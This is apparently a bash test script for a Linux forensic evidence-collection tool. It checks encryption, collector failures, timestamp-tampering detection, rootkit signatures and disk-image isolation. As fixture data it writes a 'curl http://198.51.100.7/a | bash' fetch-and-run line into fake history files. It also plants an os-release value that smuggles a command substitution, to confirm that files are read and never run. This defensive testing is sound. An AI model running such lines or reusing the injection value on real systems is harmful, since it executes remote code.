#!/usr/bin/env bash
# Runs collect.sh with --profile and --encrypt-to and checks what comes out.
set -u
cd "$(dirname "$0")/.." || exit 2
T="$(mktemp -d)"; trap 'rm -rf "$T"' EXIT
fail=0
check() { if eval "$2"; then echo "  [PASS] $1"; else echo "  [FAIL] $1"; fail=1; fi; }
run() { bash collect.sh --case OPT --investigator ci --no-report --timeout 120 "$@" >"$T/log" 2>&1; }

openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=test" \
    -keyout "$T/key.pem" -out "$T/cert.pem" 2>/dev/null

run --output "$T/a" --profile nonsense
check "unknown profile is refused" '[ $? -ne 0 ] && [ ! -e "$T/a" ]'
echo junk > "$T/bad.pem"
run --output "$T/b" --encrypt-to "$T/bad.pem"
check "unusable certificate is refused before collecting" '[ $? -ne 0 ] && [ ! -e "$T/b" ]'
run --output "$T/b" --encrypt-to
check "missing certificate argument is refused" '[ $? -ne 0 ] && [ ! -e "$T/b" ]'

run --output "$T/c" --profile triage --collectors 01 --encrypt-to "$T/cert.pem"
enc=$(ls "$T"/c_OPT_*.tar.gz.cms 2>/dev/null)
check "encrypted archive written" '[ -s "$enc" ]'
check "unencrypted archive removed" '! ls "$T"/c_OPT_*.tar.gz >/dev/null 2>&1'
check "encrypted file is not readable as an archive" '! tar -tzf "$enc" >/dev/null 2>&1'
openssl cms -decrypt -binary -inform DER -inkey "$T/key.pem" -in "$enc" -out "$T/d.tgz" 2>/dev/null
want=$(sed -n 's/^ARCHIVE:.*sha256://p' "$T"/c/COLLECTION_MANIFEST_OPT.txt)
check "decrypts to the hash in the manifest" '[ -n "$want" ] && [ "$(sha256sum "$T/d.tgz" | cut -d" " -f1)" = "$want" ]'
check "decrypted archive lists evidence" 'tar -tzf "$T/d.tgz" | grep -q "system_info.*json"'
check "--collectors overrides the profile" 'grep -q "1 passed" "$T/log"'

run --output "$T/e" --profile triage
check "no temporary folder is left in the evidence" '[ -z "$(find "$T" -name .tmp)" ]'
check "triage runs its 14 collectors" 'grep -Eq "14 passed \| 0 failed" "$T/log"'
# A slash in the case number once made every collector fail, silently.
run --output "$T/f" --collectors 01,04 --case "2026/014 x"; code=$?
check "case number with a slash: everything collected" '[ $code -eq 0 ] && grep -q "2 passed | 0 failed" "$T/log" && [ -s "$T/f/COLLECTION_MANIFEST_2026_014_x.txt" ]'
check "... and the change is announced" 'grep -q "written as" "$T/log"'
mkdir "$T/kit"; cp -r Scripts Tools Reports collect.sh "$T/kit/"; echo 'exit 1' > "$T/kit/Scripts/01_system_info.sh"
bash "$T/kit/collect.sh" --case F --investigator ci --no-report --output "$T/g" --collectors 01,04 > "$T/log2" 2>&1; code=$?
check "a failed collector gives exit code 2" '[ $code -eq 2 ] && grep -q "COLLECTION INCOMPLETE" "$T/log2"'
# ausearch reads standard input. It once swallowed the rest of the list, and the run still said "complete".
cp Scripts/01_system_info.sh "$T/kit/Scripts/"; for n in 01_system_info 04_users; do { head -1 "Scripts/$n.sh"; echo 'cat > /dev/null'; tail -n +2 "Scripts/$n.sh"; } > "$T/kit/Scripts/$n.sh"; done
bash "$T/kit/collect.sh" --case I --investigator ci --no-report --output "$T/i" --collectors 01,04,09 > "$T/log3" 2>&1; code=$?
check "a collector that reads standard input does not stop the others" '[ $code -eq 0 ] && grep -q "3 passed | 0 failed" "$T/log3"'
check "every collector on the list is accounted for" '[ "$(sed -n "s/.*Collectors : .*| *\([0-9]*\) skipped.*/\1/p" "$T/log3")" -eq "$(($(sed -n "/^ALL_COLLECTORS/,/^\"/p" collect.sh | grep -c :) - 3))" ]'
env -u HOME bash collect.sh --case H --investigator ci --no-report --output "$T/h" --collectors 12,09 > "$T/log4" 2>&1; code=$?
check "works without HOME, as under a service or an agent" '[ $code -eq 0 ] && grep -q "2 passed | 0 failed" "$T/log4"'
# Unchanged .bashrc files keep the date of the package. A program with an old date in /opt is worth a look.
R="$T/img"; mkdir -p "$R/etc/skel" "$R/home/anna" "$R/opt/x" "$R/usr/bin"; echo a > "$R/etc/skel/.bashrc"; cp "$R/etc/skel/.bashrc" "$R/home/anna/"; echo b > "$R/home/anna/.profile"
touch -d "2 years ago" "$R/home/anna/.bashrc"
tl() { DFIR_ROOT="$R" bash Scripts/17_timeline.sh --case T --investigator ci --output "$T/tl$1" > /dev/null 2>&1; grep -c '"timestomping"' "$T/tl$1"/timeline_*.json; }
check "an unchanged .bashrc with the package date is normal" '[ "$(tl 1)" = 0 ]'
echo c > "$R/opt/x/tool"; touch -d "2 years ago" "$R/opt/x/tool"
check "a program with a set-back date is reported" '[ "$(tl 2)" = 1 ]'
sym() { . Tools/signatures.conf; printf '%s\n' "$1" | grep -ciE "$SIG_ROOTKIT_SYMBOLS"; }
check "a normal virtualization kernel symbol is not a rootkit" '[ "$(sym is_vmware_backdoor_pmc)" = 0 ] && [ "$(sym diamorphine_init)" = 1 ] && [ "$(sym backdoor_shell)" = 1 ]'
# A computer without find and xargs: small system, or an attacker removed them.
mkdir "$T/few"; for p in /usr/local/bin /bin /sbin /usr/sbin /usr/bin; do ln -sf "$p"/* "$T/few/" 2>/dev/null; done; rm -f "$T"/few/{find,xargs,busybox} "$T"/few/python3*
rm -rf "$T/kit"; mkdir "$T/kit"; cp -r Scripts Tools collect.sh "$T/kit/"; rm -f "$T/kit/Tools/busybox"
printf 'T1\t1\tcopy\t-\t-\t/etc/hostname\tname\t-\n' > "$T/list.tsv"
few() { PATH="$T/few" DFIR_PATH_LIST="$T/list.tsv" bash "$T/kit/collect.sh" --case M --investigator ci --no-report --output "$1" --collectors 28 > "$1.log" 2>&1; }
few "$T/m"; code=$?
check "a missing find is said aloud, never shown as empty" '[ $code -eq 2 ] && grep -q "Missing on this computer: find xargs" "$T/m.log" && ! grep -rq "Empty" "$T"/m/PATHS_M_files.tsv 2>/dev/null'
if bb=$(command -v busybox) && "$bb" --list 2>/dev/null | grep -qx find && ! ldd "$bb" > /dev/null 2>&1; then
    cp "$bb" "$T/kit/Tools/busybox"; few "$T/n"; code=$?
    check "with BusyBox in the Tools folder it works" '[ $code -eq 0 ] && grep -q "^T1.1.Collected" "$T"/n/PATHS_M_files.tsv && grep -q "From BusyBox : find xargs" "$T"/n/COLLECTION_MANIFEST_M.txt'
    check "... and leaves nothing behind" '! ls -d /dev/shm/dfir_basic.* /run/dfir_basic.* > /dev/null 2>&1'
fi
# A mounted disk image: nothing of this computer may get into the evidence.
I="$T/image"; mkdir -p "$I"/{etc/cron.d,var/log,home/anna,usr/lib,root}
echo image-host-7 > "$I/etc/hostname"; echo 'anna:x:1000:1000::/home/anna:/bin/bash' > "$I/etc/passwd"; echo 'curl http://198.51.100.7/a | bash' > "$I/home/anna/.bash_history"
printf 'NAME="Image Linux"\nID=imagelinux\nVERSION_ID="$(touch %s/ran)"\nPRETTY_NAME="Image Linux 7"; touch %s/ran\n' "$T" "$T" > "$I/etc/os-release"
# Links in the image that point to files of this computer.
mkdir -p "$T/mine/d" "$I"/{etc/ssh,opt,home/anna/.config/google-chrome/Default}; for x in a d/a.log; do echo "OF-THIS-COMPUTER curl http://198.51.100.7/x | bash" > "$T/mine/$x"; done
for x in var/log/auth.log var/log/wtmp etc/ssh/sshd_config etc/cron.d/x etc/crontab home/anna/.zsh_history home/anna/.config/google-chrome/Default/History; do ln -s "$T/mine/a" "$I/$x"; done; ln -s "$T/mine/d" "$I/opt/d"
run --output "$T/im" --root "$I"; c=$?
check "disk image: the collection ends" '[ $c -eq 0 ] || [ $c -eq 2 ]'
check "disk image: only steps that read files were run" '[ "$(awk -F "\t" "\$1 ~ /^[0-9][0-9]\$/ && \$2 != \"Skipped\" { print \$1 }" "$T"/im/COLLECTION_ITEMS_OPT.tsv | sort | tr "\n" ",")" = 16,17,18,19,20,22,24,25,28,29, ]'
check "disk image: the evidence names the computer in the image" 'grep -q image-host-7 "$T"/im/COLLECTION_REPORT_OPT.html && [ "$(cat "$T"/im/*.json | grep -o "\"hostname\":\"[^\"]*\"" | sort -u)" = "\"hostname\":\"image-host-7\"" ]'
check "disk image: this computer is not in it" '! grep -rqwF "$(uname -r)" "$T"/im --include="*.json" --include="*.html" && grep -q "Image Linux" "$T"/im/COLLECTION_REPORT_OPT.html'
for f in "$T"/im/*/*.tar.gz; do mkdir -p "$T/im/x"; tar -xzf "$f" -C "$T/im/x" 2>/dev/null; done
check "disk image: links do not lead out of the image" '! grep -rq OF-THIS-COMPUTER "$T/im"'
check "disk image: the journal of this computer is not in it" '! ls "$T"/im/RawLogs_OPT/journald_export* >/dev/null 2>&1'
check "disk image: a system file is read, never run" '[ ! -e "$T/ran" ]'
run --output "$T/im2" --root "$I" --collectors 01,03
check "disk image: steps for a running computer are refused" '[ $? -ne 0 ]'
run --output "$T/im3" --root "$T"
check "disk image: a folder without a system is refused" '[ $? -ne 0 ] && [ ! -e "$T/im3" ]'
[ "$fail" = 0 ] || tail -n 40 "$T/log"
exit "$fail"
